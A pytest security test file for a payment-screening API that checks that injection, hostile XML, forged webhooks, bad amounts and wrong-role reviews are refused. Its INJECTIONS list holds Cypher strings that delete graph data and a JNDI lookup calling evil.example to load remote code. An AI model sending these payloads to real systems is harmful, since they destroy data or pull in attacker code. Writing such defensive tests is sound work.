import json
from pathlib import Path
from urllib.parse import quote

import httpx
import pytest
import relate
from httpx import ASGITransport

from app.config import get_settings
from app.ingest.paypal_client import PayPalClient
from app.main import app

FIXTURES = Path(__file__).resolve().parents[1] / "fixtures"
HIDDEN = "c60fb252-4df7-42ae-a267-e12b65e5f13f"

INJECTIONS = [
    "x' OR 1=1 //",
    "\"}) DETACH DELETE p //",
    "P-HA-001' OR '1'='1",
    "a; MATCH (n) DETACH DELETE n",
    "${jndi:ldap://evil.example/a}",
]

WEBHOOK_HEADERS = {
    "paypal-auth-algo": "SHA256withRSA",
    "paypal-cert-url": "https://api.paypal.com/v1/notifications/certs/CERT-sbx-recorded-0000000000000001",
    "paypal-transmission-id": "5f9a1c22-0b7d-4e6f-9a10-000000000001",
    "paypal-transmission-sig": "recorded-sandbox-transmission-signature-000000000001",
    "paypal-transmission-time": "2026-11-20T12:00:02Z",
}
EVENT = json.loads(
    (FIXTURES / "paypal" / "01-checkout-order-approved.json").read_text("utf-8")
)["event"]


def count_nodes(label: str) -> int:
    """Count nodes straight from the temporary store. Call it after the app has stopped."""
    conn = relate.connect(get_settings().relate_path)
    try:
        cursor = conn.execute(f"MATCH (n:{label}) RETURN count(n) AS n")
        return cursor.fetchmany(1)[0].data()["n"]
    finally:
        conn.close()


def paypal_mock(status: str = "SUCCESS") -> PayPalClient:
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/oauth2/token":
            token = {"access_token": "t", "token_type": "Bearer", "expires_in": 3600}
            return httpx.Response(200, json=token)
        if request.url.path == "/v1/notifications/verify-webhook-signature":
            return httpx.Response(200, json={"verification_status": status})
        return httpx.Response(404, json={})

    return PayPalClient(
        client_id="sandbox-client-id",
        client_secret="sandbox-client-secret",
        webhook_id="WH-TEST",
        transport=httpx.MockTransport(handler),
    )


async def _headers(client, user="analyst"):
    r = await client.post("/auth/login", json={"username": user, "password": f"{user}-demo"})
    return {"Authorization": f"Bearer {r.json()['token']}"}


# ---- query injection -------------------------------------------------------


@pytest.mark.parametrize("payload", INJECTIONS)
async def test_query_injection_in_a_search_is_refused_and_the_graph_is_intact(api_client, payload):
    h = await _headers(api_client)
    r = await api_client.get("/payments/lookup", params={"q": payload}, headers=h)
    assert r.status_code in (404, 422)
    # the graph is still whole: the demo payment screens, held, and the chain is fine
    ok = await api_client.post(f"/payments/{HIDDEN}/screen", headers=h)
    assert ok.json()["outcome"] == "HOLD"
    assert (await api_client.get("/decisions/verify", headers=h)).json()["ok"] is True


@pytest.mark.parametrize("payload", INJECTIONS)
async def test_query_injection_in_a_party_id_is_refused(api_client, payload):
    h = await _headers(api_client)
    r = await api_client.get(f"/parties/{quote(payload, safe='')}", headers=h)
    # 422: not a valid id. 404/307: a "/" in the text is read as a path, so no such route.
    assert r.status_code in (307, 404, 422)
    good = await api_client.get("/parties/P-HA-001", headers=h)
    assert good.status_code == 200


# ---- hostile XML -----------------------------------------------------------


@pytest.mark.parametrize("name", ["xxe.xml", "billion_laughs.xml"])
async def test_hostile_xml_is_refused_and_nothing_is_stored(app_env, name):
    async with app.router.lifespan_context(app):
        transport = ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://t") as c:
            r = await c.post(
                "/ingest/bank-message-xml",
                content=(FIXTURES / "xml" / name).read_bytes(),
                headers={"Idempotency-Key": f"hostile-{name}", "Content-Type": "application/xml"},
            )
    assert r.status_code == 400
    assert r.json()["error"] == "unsafe_xml"
    assert "root:" not in r.text  # nothing from a local file is echoed back
    assert count_nodes("BankMessage") == 0


# ---- webhooks --------------------------------------------------------------


async def test_a_forged_webhook_is_refused_and_nothing_is_stored(app_env):
    async with app.router.lifespan_context(app):
        app.state.paypal = paypal_mock("FAILURE")
        transport = ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://t") as c:
            r = await c.post("/ingest/paypal/webhook", json=EVENT, headers=WEBHOOK_HEADERS)
    assert r.status_code == 400
    assert r.json()["error"] == "invalid_signature"
    assert count_nodes("PayPalEvent") == 0


async def test_the_same_webhook_twice_is_stored_once(app_env):
    async with app.router.lifespan_context(app):
        app.state.paypal = paypal_mock()
        transport = ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://t") as c:
            first = await c.post("/ingest/paypal/webhook", json=EVENT, headers=WEBHOOK_HEADERS)
            second = await c.post("/ingest/paypal/webhook", json=EVENT, headers=WEBHOOK_HEADERS)
    assert first.json()["created"] is True
    assert second.json()["duplicate"] is True
    assert count_nodes("PayPalEvent") == 1


# ---- bad money -------------------------------------------------------------


@pytest.mark.parametrize("amount", ["-5.00", "0", "-0.01", "1e999", "NaN", "abc"])
async def test_a_bad_amount_is_refused_and_nothing_is_stored(app_env, amount):
    payment = {
        "uetr": "11111111-2222-4333-8444-5555555555aa",
        "endToEndId": "E2E-H1",
        "amount": amount,
        "currency": "USD",
        "payerId": "P-1",
        "payeeId": "P-2",
        "createdAt": "2026-11-20T10:00:00Z",
    }
    async with app.router.lifespan_context(app):
        transport = ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://t") as c:
            key = {"Idempotency-Key": f"neg-{amount}"}
            r = await c.post("/ingest/payment", json=payment, headers=key)
    assert r.status_code == 422
    assert count_nodes("Payment") == 0


# ---- wrong role ------------------------------------------------------------


async def test_a_review_by_the_wrong_role_changes_nothing(api_client):
    analyst = await _headers(api_client, "analyst")
    admin = await _headers(api_client, "admin")
    await api_client.post(f"/payments/{HIDDEN}/screen", headers=analyst)
    url = f"/payments/{HIDDEN}/review"
    body = {"action": "release"}
    assert (await api_client.post(url, json=body, headers=admin)).status_code == 403
    assert (await api_client.post(url, json=body)).status_code == 401
    lineage = (await api_client.get(f"/payments/{HIDDEN}/lineage", headers=analyst)).json()
    assert lineage["payment"]["status"] == "HELD"
    audit = (await api_client.get("/audit/verify", headers=analyst)).json()
    assert audit == {"ok": True, "checked": 0, "brokenAtId": None}